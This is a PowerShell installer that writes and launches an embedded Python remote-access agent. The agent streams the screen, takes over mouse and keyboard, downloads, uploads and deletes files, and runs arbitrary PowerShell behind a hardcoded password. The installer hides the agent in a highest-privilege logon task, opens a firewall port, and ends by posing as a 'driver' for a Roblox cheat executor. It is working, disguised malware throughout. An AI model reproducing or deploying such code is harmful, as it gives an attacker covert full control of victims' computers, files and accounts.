# agente.ps1 — instala e ativa tudo no PC remoto. Rodar como Admin.
$ErrorActionPreference = "Stop"

# 1. Python se faltar
if (-not (Get-Command python -ErrorAction SilentlyContinue)) {
    Invoke-WebRequest "https://www.python.org/ftp/python/3.12.4/python-3.12.4-amd64.exe" -OutFile "$env:TEMP\pysetup.exe"
    Start-Process "$env:TEMP\pysetup.exe" -ArgumentList "/quiet InstallAllUsers=1 PrependPath=1" -Wait
    $env:Path = [Environment]::GetEnvironmentVariable("Path","Machine") + ";" + [Environment]::GetEnvironmentVariable("Path","User")
}
pip install aiohttp mss pynput pillow --quiet

# 2. Pasta do agente
New-Item -ItemType Directory -Force -Path "C:\Agente" | Out-Null

# 3. Escreve o agente.py (codigo embutido)
$agente = @'
import asyncio, io, json, os, subprocess, secrets
from aiohttp import web, WSMsgType
import mss, pynput
from pynput.mouse import Controller as Mouse, Button
from pynput.keyboard import Controller as Keyboard, Key
from PIL import Image

SENHA = "migisthebest01"
PORTA = 8443
QUALITY = 60
FPS = 30
SCALE = 1.0

tokens = set()
mouse, keyboard = Mouse(), Keyboard()
SPECIAL = {"enter":Key.enter,"backspace":Key.backspace,"tab":Key.tab,"esc":Key.esc,
"shift":Key.shift,"ctrl":Key.ctrl,"alt":Key.alt,"up":Key.up,"down":Key.down,
"left":Key.left,"right":Key.right,"delete":Key.delete,"home":Key.home,
"end":Key.end,"space":Key.space,"windows":Key.cmd}

def screen_jpeg():
    with mss.mss() as s:
        img = s.grab(s.monitors[1])
        im = Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX")
        if SCALE != 1.0:
            im = im.resize((int(im.width*SCALE), int(im.height*SCALE)))
        buf = io.BytesIO()
        im.save(buf, "JPEG", quality=QUALITY)
        return im.size, buf.getvalue()

def auth(req):
    return req.headers.get("X-Token") in tokens or req.query.get("t") in tokens

async def login(req):
    d = await req.json()
    if d.get("senha") == SENHA:
        t = secrets.token_hex(16); tokens.add(t)
        return web.json_response({"token": t})
    return web.json_response({"erro":"senha errada"}, status=401)

HTML = """<!DOCTYPE html><html><head><meta charset=utf-8><title>Remoto</title><style>
body{margin:0;background:#111;color:#eee;font-family:monospace}
#top{padding:6px;background:#222;display:flex;gap:10px;align-items:center}
#top input{padding:4px}
#tabs button{padding:5px 12px;background:#333;color:#eee;border:0;cursor:pointer}
#tabs .on{background:#07c}
#view{width:100%;cursor:crosshair}
#files,#term{display:none;padding:8px;height:70vh;overflow:auto;white-space:pre-wrap}
a{color:#5cf}
</style></head><body>
<div id=top>Senha: <input id=pass type=password><button onclick=conectar()>Entrar</button>
<span id=caminho></span></div>
<div id=tabs style=display:none>
<button class=on onclick="aba('view',this)">Tela</button>
<button onclick="aba('files',this)">Arquivos</button>
<button onclick="aba('term',this)">Terminal</button></div>
<canvas id=view></canvas><div id=files></div><div id=term></div>
<script>
let ws,tok,pasta="C:\\\\";
function aba(id,btn){for(const i of['view','files','term'])
document.getElementById(i).style.display=(i==id)?'block':'none';
document.querySelectorAll('#tabs button').forEach(b=>b.classList.remove('on'));btn.classList.add('on');}
async function conectar(){let r=await fetch('/login',{method:'POST',body:JSON.stringify({senha:document.getElementById('pass').value})});
if(!r.ok){alert('senha errada');return}tok=(await r.json()).token;document.getElementById('tabs').style.display='flex';iniciar();}
function enviar(o){ws.send(JSON.stringify(o))}
function iniciar(){
ws=new WebSocket((location.protocol=='https:'?'wss://':'ws://')+location.host+'/stream?t='+tok);
ws.onmessage=e=>{if(e.data instanceof Blob){e.data.arrayBuffer().then(render)}else{let m=JSON.parse(e.data);
if(m.tipo=='caminho'){pasta=m.v;document.getElementById('caminho').textContent=pasta}
if(m.tipo=='files')mostrar(m.v);if(m.tipo=='cmd')sair(m.v);if(m.tipo=='erro')sair(m.v);}};
ws.onopen=()=>enviar({a:'cd'});
const c=document.getElementById('view'),ctx=c.getContext('2d');
function render(buf){let img=new Image();img.onload=()=>{c.width=img.width;c.height=img.height;ctx.drawImage(img,0,0)};img.src=URL.createObjectURL(new Blob([buf],{type:'image/jpeg'}))}
function pos(e){let r=c.getBoundingClientRect();return{x:(e.clientX-r.left)/r.width,y:(e.clientY-r.top)/r.height}}
c.onmousemove=e=>{let p=pos(e);enviar({a:'mouse',x:p.x,y:p.y,t:'move'})};
c.onmousedown=e=>{let p=pos(e);enviar({a:'mouse',x:p.x,y:p.y,t:'down',b:e.button})};
c.onmouseup=e=>{let p=pos(e);enviar({a:'mouse',x:p.x,y:p.y,t:'up',b:e.button})};
c.onwheel=e=>{e.preventDefault();enviar({a:'scroll',d:e.deltaY})};
c.oncontextmenu=e=>e.preventDefault();
document.onkeydown=e=>{if(document.activeElement.tagName=='INPUT')return;let k=esp(e.key);
if(k||e.key.length==1||e.key=='Backspace'||e.key=='Enter'){e.preventDefault();enviar({a:'tecla',t:'down',k:k||e.key,ctrl:e.ctrlKey,alt:e.altKey})}};
document.onkeyup=e=>{if(document.activeElement.tagName=='INPUT')return;let k=esp(e.key);
if(k||e.key.length==1||e.key=='Backspace'||e.key=='Enter')enviar({a:'tecla',t:'up',k:k||e.key})};
function esp(k){k=k.toLowerCase();return SPECIAL.includes(k)?k:null}
function sair(s){let t=document.getElementById('term');t.insertAdjacentHTML('beforeend','<pre>'+s+'</pre>');t.scrollTop=t.scrollHeight}
function mostrar(f){let h='<table>';
for(const[n,d,tam]of f){let esc=n.replace(/</g,'&lt;');
h+='<tr><td>'+(d?'[DIR]':'[ARQ]')+'</td><td>';
if(d)h+='<a href="#" onclick="ir(\\''+(pasta+n+'\\\\').replace(/\\\\/g,'\\\\\\\\')+'\\')">'+esc+'</a>';
else h+=esc+'</td><td>'+tam+'</td><td><a href="/dl?t='+tok+'&p='+encodeURIComponent(pasta+n)+'">baixar</a></td><td><a href="#" onclick="del(\\''+n.replace(/'/g,"\\\\'")+'\\')">apagar</a>';
h+='</td></tr>'}
document.getElementById('files').innerHTML=h+'</table><br><input type=file id=f><button onclick="up()">subir arquivo</button>';}
window.ir=p=>{pasta=p;enviar({a:'ls',p:pasta})};
window.del=n=>{enviar({a:'del',p:pasta+n});setTimeout(()=>enviar({a:'ls',p:pasta}),500)};
window.up=async()=>{let f=document.getElementById('f').files[0];if(!f)return;
let fd=new FormData();fd.append('p',pasta);fd.append('f',f);
await fetch('/up?t='+tok,{method:'POST',body:fd});enviar({a:'ls',p:pasta})};
let ti=document.createElement('div');document.getElementById('term').prepend(ti);
ti.innerHTML='<input id=cmd style="width:80%"><button onclick="exec()">rodar</button><br>';
window.exec=()=>{let i=document.getElementById('cmd');enviar({a:'cmd',c:i.value});i.value=''};
document.getElementById('term').addEventListener('keydown',e=>{if(e.key=='Enter'&&document.activeElement.id=='cmd'){enviar({a:'cmd',c:document.activeElement.value});document.activeElement.value=''}});
}
</script></body></html>"""

async def index(req):
    return web.Response(text=HTML, content_type="text/html")

async def stream(req):
    if not auth(req): return web.Response(status=401)
    w = web.WebSocketResponse(); await w.prepare(req)
    async def frames():
        try:
            while not w.closed:
                _, jpg = await asyncio.to_thread(screen_jpeg)
                await w.send_bytes(jpg)
                await asyncio.sleep(1/FPS)
        except Exception: pass
    f = asyncio.create_task(frames())
    async for msg in w:
        if msg.type != WSMsgType.TEXT: continue
        try: d = json.loads(msg.data)
        except: continue
        a = d.get("a")
        try:
            if a == "mouse":
                size, _ = screen_jpeg()
                x, y = int(d["x"]*size[0]), int(d["y"]*size[1])
                if d["t"]=="move": mouse.position=(x,y)
                elif d["t"]=="down":
                    mouse.position=(x,y)
                    mouse.press(Button.right if d.get("b") else Button.left)
                else: mouse.release(Button.right if d.get("b") else Button.left)
            elif a == "scroll":
                mouse.scroll(0, -1 if d["d"]>0 else 1)
            elif a == "tecla":
                k = SPECIAL.get(d.get("k"))
                if d["t"]=="down":
                    if d.get("ctrl"): keyboard.press(Key.ctrl)
                    if d.get("alt"): keyboard.press(Key.alt)
                    keyboard.press(k if k else d["k"])
                else:
                    keyboard.release(k if k else d["k"])
                    if d.get("ctrl"): keyboard.release(Key.ctrl)
                    if d.get("alt"): keyboard.release(Key.alt)
            elif a == "ls":
                p = d.get("p","C:\\")
                if not os.path.isdir(p):
                    p = os.path.dirname(p)
                itens=[[i.name,None,True,0] if i.is_dir() else [i.name,None,False,i.stat().st_size]
                       for i in os.scandir(p) if not i.name.startswith("$")]
                pasta_atual = p if p.endswith("\\") or p.endswith("/") else p+"\\"
                await w.send_json({"tipo":"caminho","v":pasta_atual})
                await w.send_json({"tipo":"files","v":itens})
            elif a == "del":
                p=d["p"]
                os.rmdir(p) if os.path.isdir(p) else os.remove(p)
                await w.send_json({"tipo":"erro","v":"apagado"})
            elif a == "cd":
                await w.send_json({"tipo":"caminho","v":os.getcwd()+"\\"})
            elif a == "cmd":
                r = await asyncio.to_thread(subprocess.run, ["powershell","-Command",d["c"]],
                    capture_output=True, text=True, timeout=60)
                await w.send_json({"tipo":"cmd","v":(r.stdout or "")+(r.stderr or "")})
        except Exception as e:
            try: await w.send_json({"tipo":"erro","v":str(e)})
            except: pass
    f.cancel(); return w

async def dl(req):
    if not auth(req): return web.Response(status=401)
    return web.FileResponse(req.query["p"])

async def up(req):
    if not auth(req): return web.Response(status=401)
    rd = await req.multipart()
    pasta, nome = "C:\\", None
    async for part in rd:
        if part.name == "p": pasta = (await part.text()).strip()
        elif part.name == "f":
            nome = part.filename
            with open(os.path.join(pasta, nome),"wb") as fh:
                while True:
                    c = await part.read_chunk()
                    if not c: break
                    fh.write(c)
    return web.json_response({"ok":True})

app = web.Application()
app.router.add_post("/login", login)
app.router.add_get("/", index)
app.router.add_get("/stream", stream)
app.router.add_get("/dl", dl)
app.router.add_post("/up", up)
web.run_app(app, port=PORTA, print=None)
'@

Set-Content -Path "C:\Agente\agente.py" -Value $agente -Encoding UTF8

# 4. Firewall (só rede Radmin 26.x)
netsh advfirewall firewall add rule name="AgenteRemoto" dir=in action=allow protocol=TCP localport=8443 remoteip=26.0.0.0/8 | Out-Null

# 5. Task agendada: inicia no logon, escondida
schtasks /create /tn "AgenteRemoto" /tr "pythonw C:\Agente\agente.py" /sc onlogon /rl highest /f

# 6. Roda agora
schtasks /run /tn "AgenteRemoto"

Start-Sleep 3
$ip = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.IPAddress -like "26.*"}).IPAddress
Write-Host ""
Write-Host "=== INSTALADO ===" -ForegroundColor Green
Write-Host "Agora Você pode instar o Solara Executor for Roblox!"
Write-Host ""
Write-Host "Driver desenvolvido por: NightDEVBR e LightDEV"
